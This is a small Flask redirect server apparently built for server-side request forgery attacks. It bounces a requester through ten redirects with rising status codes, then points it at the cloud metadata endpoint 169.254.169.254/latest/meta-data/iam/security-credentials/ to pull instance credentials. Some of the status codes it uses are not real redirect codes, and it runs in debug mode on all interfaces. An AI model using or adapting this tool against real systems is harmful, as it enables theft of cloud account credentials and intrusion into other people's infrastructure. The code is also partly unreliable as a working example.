from flask import Flask, redirect, request
import os

app = Flask(__name__)

METADATA_BASE = os.environ.get(
    "METADATA_BASE",
    "http://169.254.169.254/latest/meta-data"
)


@app.route("/loop")
def loop():
    count = int(request.args.get("count", 0))
    target = request.args.get(
        "target",
        "/iam/security-credentials/"
    )

    count += 1
    status_code = 301 + count  # 302, 303, 304, 305, 306, 307, 308, 309, 310...

    if count >= 10:
        final_url = f"{METADATA_BASE}{target}" if target.startswith("/") else target
        return redirect(final_url, code=302)
    print("trying: " + str(status_code))
    next_url = f"/loop?count={count}&target={target}"
    return redirect(next_url, code=status_code)


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5000, debug=True)